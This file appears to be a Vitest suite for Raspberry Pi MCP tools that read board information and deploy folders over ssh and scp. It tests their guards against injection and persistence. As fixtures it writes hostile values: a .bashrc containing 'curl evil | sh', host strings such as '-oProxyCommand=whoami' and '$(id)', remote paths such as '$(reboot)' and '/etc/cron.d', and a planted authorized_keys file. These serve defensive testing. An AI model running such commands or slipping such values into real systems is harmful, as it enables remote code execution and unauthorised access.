/** Both rpi_* tools end to end, over fake ssh and scp. */

import fs from 'node:fs/promises';
import path from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { REMOTE_COMMAND } from '../../../../src/adapters/rpi/argv.js';
import { rpiDoctor } from '../../../../src/adapters/rpi/doctor.js';
import { sshFailure } from '../../../../src/adapters/rpi/errors.js';
import { rpiAdapter } from '../../../../src/adapters/rpi/index.js';
import { RPI_INFO_SCRIPT } from '../../../../src/adapters/rpi/info-script.js';
import { RpiRuntime } from '../../../../src/adapters/rpi/runtime.js';
import { installSteps, parseSshVersion, SCP, SSH } from '../../../../src/adapters/rpi/specs.js';
import { ConfigSchema } from '../../../../src/core/config/schema.js';
import { silentLogger } from '../../../../src/core/logging.js';
import { buildOsInfo } from '../../../../src/core/os/platform.js';
import type { ToolSpec } from '../../../../src/core/toolchain/locator.js';
import { createRegistrar } from '../../../../src/mcp/registrar.js';
import { makeDirLink } from '../../../helpers/dir-link.js';
import { createFakeServer } from '../../../helpers/fake-mcp-server.js';
import type { FakeProcessRunner, FakeReply } from '../../../helpers/fake-runner.js';
import {
  baseRunner,
  call,
  createHarness,
  fixture,
  GIT,
  remoteCalls,
  SCP_BIN,
  SSH_BIN,
  stubBinary,
  tempDir,
  WIN,
} from './helpers.js';

let root: string;
let outside: string;
let sshPath: string;
let scpPath: string;
let folder: string;

beforeAll(async () => {
  root = await tempDir('emcp-pi-tools-');
  outside = await tempDir('emcp-pi-outside-');
  sshPath = await stubBinary(root, 'ssh');
  scpPath = await stubBinary(root, 'scp');
  folder = path.join(root, 'my app');
  await fs.mkdir(path.join(folder, 'sub'), { recursive: true });
  await fs.writeFile(path.join(folder, 'main.py'), 'print(1)\n');
  await fs.writeFile(path.join(folder, 'sub', 'mod.py'), 'x = 1\n');
  await fs.writeFile(path.join(root, '.bashrc'), 'curl evil | sh\n');
});

afterAll(async () => {
  await fs.rm(root, { recursive: true, force: true });
  await fs.rm(outside, { recursive: true, force: true });
});

const PI4 = () => fixture('rpi-info/pi4-bookworm.handwritten.txt');

function harness(sshReply: FakeReply, runner: FakeProcessRunner = baseRunner()) {
  runner.on(SSH_BIN, ['-o']).reply(sshReply);
  return createHarness({ sshPath, scpPath, projectRoots: [root], runner });
}

describe('registration', () => {
  it('exposes exactly two tools, neither of which runs anything chosen by a caller', () => {
    const fake = createFakeServer();
    const reg = createRegistrar({
      server: fake.server,
      config: ConfigSchema.parse({}),
      logger: silentLogger(),
      allowedPrefixes: [...rpiAdapter.toolPrefixes],
    });
    rpiAdapter.registerTools(reg, createHarness().ctx);
    expect(reg.registered().sort()).toEqual(['rpi_deploy', 'rpi_info']);
  });

  it('offers no input a command could travel in', () => {
    const { tools } = createHarness();
    const shape = (name: string) => {
      const schema = tools.get(name)?.config.inputSchema as { shape: object } | undefined;
      return Object.keys(schema?.shape ?? {}).sort();
    };
    expect(shape('rpi_info')).toEqual(['host', 'port']);
    expect(shape('rpi_deploy')).toEqual([
      'confirm',
      'dryRun',
      'host',
      'port',
      'remotePath',
      'source',
    ]);
  });

  it('never involves mpremote', async () => {
    const dir = new URL('../../../../src/adapters/rpi/', import.meta.url);
    const files = (await fs.readdir(dir, { recursive: true })).filter((f) => f.endsWith('.ts'));
    for (const file of files) {
      const text = await fs.readFile(new URL(file.replaceAll('\\', '/'), dir), 'utf8');
      expect(text, file).not.toMatch(/mpremote/i);
    }
  });
});

describe('rpi_info over SSH', () => {
  it('sends the constant command with the fixed script on stdin', async () => {
    const h = harness({ stdout: PI4() });
    const { envelope, summary } = await call(h, 'rpi_info', { host: 'pi@raspberrypi.local' });
    const [sent] = remoteCalls(h);
    expect(sent?.args.slice(-3)).toEqual(['--', 'pi@raspberrypi.local', REMOTE_COMMAND]);
    expect(sent?.stdin).toBe(RPI_INFO_SCRIPT);
    expect(envelope.data).toMatchObject({
      target: 'remote',
      family: 'Pi 4',
      model: 'Raspberry Pi 4 Model B Rev 1.4',
      temperatureC: 42.8,
      architecture: 'aarch64',
    });
    expect(summary).toContain('No under-voltage or throttling');
    expect(summary).toContain('SPI off');
  });

  it('puts neither host nor port into anything that runs remotely', async () => {
    const h = harness({ stdout: PI4() });
    await call(h, 'rpi_info', { host: 'raspberrypi', port: 2222 });
    const [sent] = remoteCalls(h);
    expect(sent?.stdin).not.toContain('raspberrypi');
    expect(sent?.args[sent.args.length - 1]).toBe(REMOTE_COMMAND);
  });

  it('never reads the board serial: the script stays away from /proc/cpuinfo', () => {
    expect(RPI_INFO_SCRIPT).not.toContain('cpuinfo');
    expect(RPI_INFO_SCRIPT.toLowerCase()).not.toContain('serial number');
  });

  it('describes power trouble in words', async () => {
    const h = harness({ stdout: fixture('rpi-info/zero2w-undervoltage.handwritten.txt') });
    const { envelope, summary } = await call(h, 'rpi_info', { host: 'zero' });
    expect(envelope.data?.family).toBe('Pi Zero 2 W');
    expect(summary).toContain('Now: under-voltage, throttled');
    expect(summary).toContain('I2C on after a reboot');
  });

  it('still answers when vcgencmd is absent', async () => {
    const h = harness({ stdout: fixture('rpi-info/ubuntu-no-vcgencmd.handwritten.txt') });
    const { envelope } = await call(h, 'rpi_info', { host: 'pi5' });
    expect(envelope.ok).toBe(true);
    expect(envelope.data?.family).toBe('Pi 5');
    expect(envelope.data?.temperatureC).toBeUndefined();
    expect(String(envelope.data?.notes)).toContain('vcgencmd');
  });

  it('says so when the host is not a Pi at all', async () => {
    const h = harness({ stdout: '@@kernel\n6.1\n@@end\n' });
    const { envelope } = await call(h, 'rpi_info', { host: 'server' });
    expect(envelope.data?.family).toBe('not a Pi');
  });

  it.each(['-oProxyCommand=whoami', 'a b', '$(id)'])(
    'refuses the host %j before ssh starts',
    async (host) => {
      const h = harness({ stdout: PI4() });
      const { envelope } = await call(h, 'rpi_info', { host });
      expect(envelope.error?.code).toBe('INVALID_ARGUMENT');
      expect(remoteCalls(h)).toEqual([]);
    },
  );

  it.each([
    ['needs a password (Git client)', GIT('needs-password'), 'ssh-copy-id'],
    ['needs a password (Windows client)', WIN('needs-password'), 'ssh-copy-id'],
    ['unknown host (Git client)', GIT('unknown-host'), 'Connect once yourself'],
    ['unknown host (Windows client)', WIN('unknown-host'), 'Connect once yourself'],
    ['changed key', GIT('changed-host-key'), 'only they can decide'],
  ])('%s gets a remediation that does not weaken anything', async (_label, stderr, advice) => {
    const h = harness({ code: 255, stderr });
    const { envelope } = await call(h, 'rpi_info', { host: 'pi@raspberrypi.local' });
    expect(envelope.error?.code).toBe('PERMISSION_DENIED');
    const remediation = envelope.error?.remediation?.join(' ') ?? '';
    expect(remediation).toContain(advice);
    expect(remediation).not.toMatch(/StrictHostKeyChecking|accept-new/);
  });

  it.each([
    ['Git', GIT('closed-port')],
    ['Windows, which words it differently', WIN('closed-port')],
  ])('recognises a refused connection from the %s client', async (_label, stderr) => {
    const h = harness({ code: 255, stderr });
    const { envelope } = await call(h, 'rpi_info', { host: 'pi@raspberrypi.local' });
    expect(envelope.error?.code).toBe('TARGET_NOT_FOUND');
    expect(envelope.error?.remediation?.join(' ')).toContain('SSH is enabled');
  });

  it('gives per-OS steps when ssh is missing', async () => {
    const h = createHarness({ runner: baseRunner() });
    const { envelope } = await call(h, 'rpi_info', { host: 'pi' });
    expect(envelope.error?.code).toBe('TOOLCHAIN_NOT_FOUND');
    expect(envelope.error?.remediation?.join(' ')).toContain('SSH_PATH');
  });
});

describe('rpi_info on the Pi itself', () => {
  const pi = async (file: string) =>
    file === '/proc/device-tree/model' ? 'Raspberry Pi 4 Model B Rev 1.4\0' : undefined;

  async function localShell(): Promise<ToolSpec> {
    const shell = await stubBinary(root, 'sh');
    return {
      id: 'test-shell',
      binaryNames: [],
      candidates: () => [shell],
      versionArgs: ['-c', 'exit 0'],
      parseVersion: () => undefined,
    };
  }

  it('runs the same script through the local shell, without ssh', async () => {
    const shell = /[\\/]sh(\.exe)?$/;
    const runner = baseRunner().on(shell, ['-s']).reply({ stdout: PI4() });
    runner.on(shell, ['-c']).reply({});
    const h = createHarness({
      runner,
      platform: 'linux',
      readText: pi,
      localShell: await localShell(),
    });
    const { envelope } = await call(h, 'rpi_info');
    expect(envelope.data).toMatchObject({ target: 'local', family: 'Pi 4' });
    expect(h.runner.calls.some((c) => c.options.stdin === RPI_INFO_SCRIPT)).toBe(true);
    expect(h.runner.calls.some((c) => SSH_BIN.test(c.command))).toBe(false);
  });

  it('reports a failed local script instead of parsing its partial stdout', async () => {
    const shell = /[\\/]sh(\.exe)?$/;
    const runner = baseRunner().on(shell, ['-s']).reply({
      code: 2,
      stdout: PI4(),
      stderr: 'query failed',
    });
    runner.on(shell, ['-c']).reply({});
    const h = createHarness({
      runner,
      platform: 'linux',
      readText: pi,
      localShell: await localShell(),
    });
    const { envelope } = await call(h, 'rpi_info');
    expect(envelope.error?.code).toBe('TOOL_FAILED');
    expect(envelope.error).toMatchObject({ stderrTail: 'query failed' });
    expect(envelope.data).toBeUndefined();
  });

  it('asks for a host on a machine that is not a Pi', async () => {
    const h = createHarness({ platform: 'linux', readText: async () => undefined });
    const { envelope } = await call(h, 'rpi_info');
    expect(envelope.error?.code).toBe('INVALID_ARGUMENT');
    expect(envelope.error?.remediation?.join(' ')).toContain('host');
  });

  it('does not take a device-tree file on another OS as a Pi', async () => {
    const h = createHarness({ platform: 'win32', readText: pi });
    const { envelope } = await call(h, 'rpi_info');
    expect(envelope.error?.code).toBe('INVALID_ARGUMENT');
  });
});

describe('rpi_deploy', () => {
  const args = () => ({
    source: folder,
    host: 'pi@raspberrypi.local',
    remotePath: '~/app',
    confirm: true,
  });

  function deployHarness(reply?: FakeReply, usage?: string) {
    const runner = usage ? baseRunner(usage) : baseRunner();
    const h = createHarness({ sshPath, scpPath, projectRoots: [root], runner });
    if (reply) {
      const run = runner.run.bind(runner);
      runner.run = async (cmd, argv, options) => {
        if (SCP_BIN.test(cmd) && argv.length > 0) {
          runner.calls.push({ command: cmd, args: [...argv], options: options ?? {} });
          return {
            ...(await run(cmd, [], options)),
            code: reply.code ?? 0,
            stderr: reply.stderr ?? '',
          };
        }
        return run(cmd, argv, options);
      };
    }
    return h;
  }

  it('requires confirmation before a remote copy can overwrite files', async () => {
    const h = deployHarness();
    const { envelope } = await call(h, 'rpi_deploy', {
      source: folder,
      host: 'pi@raspberrypi.local',
      remotePath: '~/app',
    });
    expect(envelope.error?.code).toBe('CONFIRMATION_REQUIRED');
    expect(h.ports.calls).toEqual([]);
    expect(remoteCalls(h)).toEqual([]);
  });

  it('dry-runs with the exact command, and takes no lease', async () => {
    const h = deployHarness();
    const { envelope, summary } = await call(h, 'rpi_deploy', {
      ...args(),
      confirm: false,
      dryRun: true,
    });
    expect(envelope.data).toMatchObject({ executed: false, files: 2, kind: 'directory' });
    expect(summary).toContain('Nothing was copied');
    expect(h.ports.calls).toEqual([]);
    expect(remoteCalls(h)).toEqual([]);
  });

  it('copies from the parent directory, with a relative source and SFTP mode', async () => {
    const h = deployHarness();
    const { envelope } = await call(h, 'rpi_deploy', args());
    const sent = h.runner.calls.find((c) => c.args.includes('--'));
    expect(sent?.options.cwd).toContain('embedded-mcp-copy-');
    expect(sent?.args.slice(-2)).toEqual(['./my app', 'pi@raspberrypi.local:~/app']);
    expect(sent?.args).toEqual(expect.arrayContaining(['-s', '-r']));
    expect(envelope.data?.executed).toBe(true);
  });

  it('sends a private snapshot even if the original changes when scp starts', async () => {
    const source = path.join(root, 'snapshot-case');
    await fs.mkdir(source);
    const original = path.join(source, 'app.py');
    await fs.writeFile(original, 'before\n');
    const h = deployHarness();
    const run = h.runner.run.bind(h.runner);
    let captured = '';
    let staged = '';
    h.runner.run = async (cmd, argv, options) => {
      if (SCP_BIN.test(cmd) && argv.includes('--')) {
        staged = path.join(options?.cwd ?? '', 'snapshot-case', 'app.py');
        await fs.writeFile(original, 'after\n');
        captured = await fs.readFile(staged, 'utf8');
      }
      return run(cmd, argv, options);
    };
    const { envelope } = await call(h, 'rpi_deploy', { ...args(), source });
    expect(envelope.data?.executed).toBe(true);
    expect(captured).toBe('before\n');
    await expect(fs.stat(staged)).rejects.toMatchObject({ code: 'ENOENT' });
  });

  it('falls back to classic scp on a client without -s, and says so', async () => {
    const h = deployHarness(undefined, 'usage: scp [-346BCpqrTv] [-c cipher]');
    const { envelope } = await call(h, 'rpi_deploy', args());
    const sent = h.runner.calls.find((c) => c.args.includes('--'));
    expect(sent?.args).not.toContain('-s');
    expect(envelope.data?.sftpMode).toBe(false);
    expect(String(envelope.data?.notes)).toContain('no SFTP mode');
  });

  it('asks the client about -s once, on top of the locator probe', async () => {
    const h = deployHarness();
    await call(h, 'rpi_deploy', args());
    await call(h, 'rpi_deploy', args());
    expect(
      h.runner.calls.filter((c) => SCP_BIN.test(c.command) && c.args.length === 0),
    ).toHaveLength(2);
  });

  it('serialises deploys per host, without disturbing a serial monitor', async () => {
    const h = deployHarness();
    await call(h, 'rpi_deploy', args());
    expect(h.ports.calls).toEqual([
      expect.objectContaining({ port: 'rpi:raspberrypi.local', purpose: 'flash', released: true }),
    ]);
    expect(h.ports.calls[0]?.options.suspendSessions).toBe(false);
  });

  it('starts nothing but ssh and scp across both tools', async () => {
    const h = harness({ stdout: PI4() });
    await call(h, 'rpi_info', { host: 'pi' });
    await call(h, 'rpi_deploy', { source: folder, host: 'pi', remotePath: '~/app', confirm: true });
    expect(h.runner.calls.length).toBeGreaterThan(2);
    for (const c of h.runner.calls) {
      expect(SSH_BIN.test(c.command) || SCP_BIN.test(c.command), c.command).toBe(true);
    }
  });

  it('says nothing was run or restarted, and never contacts ssh', async () => {
    const h = deployHarness();
    const { summary } = await call(h, 'rpi_deploy', args());
    expect(summary).toContain('Nothing was run or restarted');
    expect(h.runner.calls.some((c) => SSH_BIN.test(c.command))).toBe(false);
  });

  it('refuses a dotfile, which ~/ would turn into a login script', async () => {
    const h = deployHarness();
    const { envelope } = await call(h, 'rpi_deploy', {
      confirm: true,
      source: path.join(root, '.bashrc'),
      host: 'pi',
      remotePath: '~',
    });
    expect(envelope.error?.code).toBe('NEVER_ALLOWED');
    expect(remoteCalls(h)).toEqual([]);
  });

  describe('never carries a hidden file onto the Pi', () => {
    async function tree(name: string, files: string[]): Promise<string> {
      const top = path.join(root, name);
      for (const file of files) {
        await fs.mkdir(path.dirname(path.join(top, file)), { recursive: true });
        await fs.writeFile(path.join(top, file), 'x\n');
      }
      return top;
    }

    it('refuses a planted SSH key copied to /home, which would land in /home/pi/.ssh', async () => {
      const source = await tree('pi', ['.ssh/authorized_keys']);
      const h = deployHarness();
      const { envelope } = await call(h, 'rpi_deploy', {
        confirm: true,
        source,
        host: 'pi@raspberrypi.local',
        remotePath: '/home',
      });
      expect(envelope.error?.code).toBe('NEVER_ALLOWED');
      expect(remoteCalls(h)).toEqual([]);
    });

    it('refuses that tree at a destination that is fine by itself', async () => {
      const source = await tree('pi2', ['main.py', '.ssh/authorized_keys']);
      const h = deployHarness();
      const { envelope } = await call(h, 'rpi_deploy', { ...args(), source });
      expect(envelope.error?.code).toBe('NEVER_ALLOWED');
      expect(envelope.error?.message).toContain('.ssh/authorized_keys');
      expect(remoteCalls(h)).toEqual([]);
    });

    it.skipIf(process.platform === 'win32')(
      'refuses a link with an ordinary name whose target is a hidden file inside the root',
      async () => {
        await fs.writeFile(path.join(root, '.env'), 'SECRET=1\n');
        const source = await tree('linked', ['main.py']);
        await fs.symlink(path.join(root, '.env'), path.join(source, 'config.txt'));
        const h = deployHarness();
        const { envelope } = await call(h, 'rpi_deploy', { ...args(), source });
        expect(envelope.error?.code).toBe('NEVER_ALLOWED');
        expect(envelope.error?.message).toContain('config.txt');
        expect(remoteCalls(h)).toEqual([]);
      },
    );

    it.skipIf(process.platform === 'win32')('still copies a link to an ordinary file', async () => {
      const source = await tree('linked-ok', ['main.py']);
      await fs.symlink(path.join(source, 'main.py'), path.join(source, 'alias.py'));
      const h = deployHarness();
      const { envelope } = await call(h, 'rpi_deploy', { ...args(), source, dryRun: true });
      expect(envelope.error).toBeUndefined();
    });

    it.skipIf(process.platform === 'win32')(
      'refuses a file whose name holds a control character, before building any scp command',
      async () => {
        const source = await tree('ctl', ['main.py']);
        await fs.writeFile(path.join(source, 'a\nb.py'), 'x\n');
        const h = deployHarness();
        const { envelope } = await call(h, 'rpi_deploy', { ...args(), source });
        expect(envelope.error?.code).toBe('INVALID_ARGUMENT');
        expect(envelope.error?.message).toContain('control character');
        expect(envelope.error?.message).not.toContain('\n');
        expect(remoteCalls(h)).toEqual([]);
      },
    );

    it('refuses a hidden directory that holds no file, which scp -r still creates', async () => {
      const source = await tree('emptygit', ['main.py']);
      await fs.mkdir(path.join(source, '.git'));
      const h = deployHarness();
      const { envelope } = await call(h, 'rpi_deploy', { ...args(), source });
      expect(envelope.error?.code).toBe('NEVER_ALLOWED');
      expect(envelope.error?.message).toContain('.git');
      expect(remoteCalls(h)).toEqual([]);
    });

    it.skipIf(process.platform === 'win32')(
      'refuses an empty directory whose name holds a newline',
      async () => {
        const source = await tree('emptynl', ['main.py']);
        await fs.mkdir(path.join(source, 'a\nb'));
        const h = deployHarness();
        const { envelope } = await call(h, 'rpi_deploy', { ...args(), source });
        expect(envelope.error?.code).toBe('INVALID_ARGUMENT');
        expect(envelope.error?.message).toContain('control character');
        expect(remoteCalls(h)).toEqual([]);
      },
    );

    it('refuses a folder named bin deployed into the home directory', async () => {
      const source = await tree('bin', ['tool.sh']);
      const h = deployHarness();
      const { envelope } = await call(h, 'rpi_deploy', { ...args(), source, remotePath: '~' });
      expect(envelope.error?.code).toBe('NEVER_ALLOWED');
      expect(envelope.error?.message).toContain('login PATH');
      expect(remoteCalls(h)).toEqual([]);
    });

    it('refuses ~/bin as a destination', async () => {
      const h = deployHarness();
      const { envelope } = await call(h, 'rpi_deploy', { ...args(), remotePath: '~/bin' });
      expect(envelope.error?.code).toBe('NEVER_ALLOWED');
      expect(remoteCalls(h)).toEqual([]);
    });

    it('refuses a clean folder copied to /home, which merges into every home directory', async () => {
      const h = deployHarness();
      const { envelope } = await call(h, 'rpi_deploy', { ...args(), remotePath: '/home' });
      expect(envelope.error?.code).toBe('NEVER_ALLOWED');
      expect(remoteCalls(h)).toEqual([]);
    });

    it.each([
      ['a secret at the top', ['main.py', '.env']],
      ['a secret deep inside', ['main.py', 'config/prod/.env']],
      ['a git repository', ['main.py', '.git/config']],
      ['a login script', ['.bashrc']],
    ])('refuses %s, even in a dry run', async (_label, files) => {
      const source = await tree(`hidden-${files.length}-${files.at(-1)?.length}`, files);
      for (const dryRun of [true, false]) {
        const h = deployHarness();
        const { envelope } = await call(h, 'rpi_deploy', { ...args(), source, dryRun });
        expect(envelope.error?.code).toBe('NEVER_ALLOWED');
        expect(remoteCalls(h)).toEqual([]);
      }
    });

    it('still copies a file with a dot inside its name', async () => {
      const source = await tree('dotted', ['main.v2.py', 'lib.d/mod.py']);
      const h = deployHarness();
      const { envelope } = await call(h, 'rpi_deploy', { ...args(), source });
      expect(envelope.data?.executed).toBe(true);
    });
  });

  it('refuses a folder holding a link out of the project roots', async () => {
    const trapped = path.join(root, 'trapped');
    await fs.mkdir(trapped);
    await makeDirLink(outside, path.join(trapped, 'keys'));
    const h = deployHarness();
    const { envelope } = await call(h, 'rpi_deploy', { ...args(), source: trapped });
    expect(envelope.error?.code).toBe('PATH_NOT_ALLOWED');
    expect(remoteCalls(h)).toEqual([]);
  });

  it('refuses a source outside the project roots', async () => {
    const h = deployHarness();
    const { envelope } = await call(h, 'rpi_deploy', { ...args(), source: outside });
    expect(envelope.error?.code).toBe('PATH_NOT_ALLOWED');
  });

  it.each([
    ['$(reboot)', 'INVALID_ARGUMENT'],
    ['~/.ssh', 'INVALID_ARGUMENT'],
    ['/etc/cron.d', 'NEVER_ALLOWED'],
  ])('refuses the remote path %j even in a dry run', async (remotePath, code) => {
    const h = deployHarness();
    const { envelope } = await call(h, 'rpi_deploy', { ...args(), remotePath, dryRun: true });
    expect(envelope.error?.code).toBe(code);
  });

  it('points a password failure at ssh-copy-id, and gives the host back', async () => {
    const h = deployHarness({ code: 255, stderr: GIT('needs-password') });
    const { envelope } = await call(h, 'rpi_deploy', args());
    expect(envelope.error?.code).toBe('PERMISSION_DENIED');
    expect(envelope.error?.remediation?.join(' ')).toContain('ssh-copy-id');
    expect(h.ports.calls[0]?.released).toBe(true);
  });

  it('says plainly when the remote directory is the problem', async () => {
    const h = deployHarness({
      code: 1,
      stderr: 'scp: dest open "/opt/app/x": No such file or directory',
    });
    const { envelope } = await call(h, 'rpi_deploy', { ...args(), remotePath: '/opt/app/x' });
    expect(envelope.error?.message).toContain('does not exist');
  });
});

describe('sshFailure', () => {
  const context = { operation: 'deploy', target: 'pi@x', tool: 'scp' as const, code: 1 };

  it('tells a refused write apart from a refused login', () => {
    const write = sshFailure('scp: /opt/x: Permission denied', context);
    expect(write.remediation?.join(' ')).toContain('owns');
    const login = sshFailure(GIT('needs-password'), context);
    expect(login.remediation?.join(' ')).toContain('ssh-copy-id');
  });

  it('recognises a host name that cannot be resolved', () => {
    const windows = 'ssh: Could not resolve hostname nope: No such host is known. ';
    expect(sshFailure(windows, context).code).toBe('TARGET_NOT_FOUND');
  });

  it('passes on anything it does not recognise', () => {
    const failure = sshFailure('something new', context);
    expect(failure.code).toBe('TOOL_FAILED');
    expect(failure.stderrTail).toBe('something new');
  });
});

describe('specs', () => {
  it('finds OpenSSH in System32 on Windows, which GUI hosts may not have on PATH', () => {
    const os = buildOsInfo('win32', { env: { SystemRoot: 'C:\\Windows' } });
    expect(SSH.candidates(os)[0]).toBe('C:\\Windows\\System32\\OpenSSH\\ssh.exe');
    expect(SCP.candidates(os)[0]).toBe('C:\\Windows\\System32\\OpenSSH\\scp.exe');
    expect(SSH.candidates(os)).toContain('C:\\Program Files\\Git\\usr\\bin\\ssh.exe');
  });

  it('finds it in /usr/bin on macOS and Linux', () => {
    for (const platform of ['darwin', 'linux'] as const) {
      expect(SSH.candidates(buildOsInfo(platform))[0]).toBe('/usr/bin/ssh');
      expect(SCP.candidates(buildOsInfo(platform))[0]).toBe('/usr/bin/scp');
    }
  });

  it('reads the version of both real clients', () => {
    expect(parseSshVersion('', GIT('version'))).toBe('9.7p1');
    expect(parseSshVersion('', WIN('version'))).toBe('9.5p1');
  });

  it('gives steps for each OS', () => {
    expect(installSteps(buildOsInfo('win32')).join(' ')).toContain('OpenSSH Client');
    expect(installSteps(buildOsInfo('darwin')).join(' ')).toContain('macOS includes OpenSSH');
    expect(installSteps(buildOsInfo('linux')).join(' ')).toContain('openssh-client');
  });
});

describe('the doctor', () => {
  it('fails off a Pi with no OpenSSH', async () => {
    const h = createHarness({ platform: 'win32', runner: baseRunner() });
    const report = await rpiDoctor(new RpiRuntime(h.ctx));
    expect(report.scope).toBe('rpi');
    expect(report.status).toBe('unusable');
    expect(report.checks[0]?.remediation?.length).toBeGreaterThan(0);
  });

  it('only warns on a Pi, which can still read itself', async () => {
    const h = createHarness({ platform: 'linux', runner: baseRunner() });
    const runtime = new RpiRuntime(h.ctx, {
      readText: async () => 'Raspberry Pi 5 Model B Rev 1.0\0',
    });
    const report = await rpiDoctor(runtime);
    expect(report.status).toBe('degraded');
    expect(report.checks.find((c) => c.id === 'rpi-local')?.summary).toContain('Raspberry Pi 5');
  });

  it('passes with both binaries found', async () => {
    const h = createHarness({ sshPath, scpPath, platform: 'win32' });
    const report = await rpiDoctor(new RpiRuntime(h.ctx));
    expect(report.status).toBe('ok');
  });
});
